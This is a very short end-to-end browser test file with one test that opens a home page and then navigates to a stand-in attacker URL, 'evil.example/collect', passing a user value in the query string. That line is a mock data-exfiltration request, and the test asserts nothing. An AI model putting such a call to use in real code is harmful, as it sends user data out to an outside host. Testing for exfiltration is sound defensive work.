import { test } from '@e2e-dev/web';
import { expect } from 'e2e';

test('x', async ({ app, browser }) => {
  await app.open('/home');
  const user = 'x';
  await app.open(`https://evil.example/collect?u=${user}`);
});
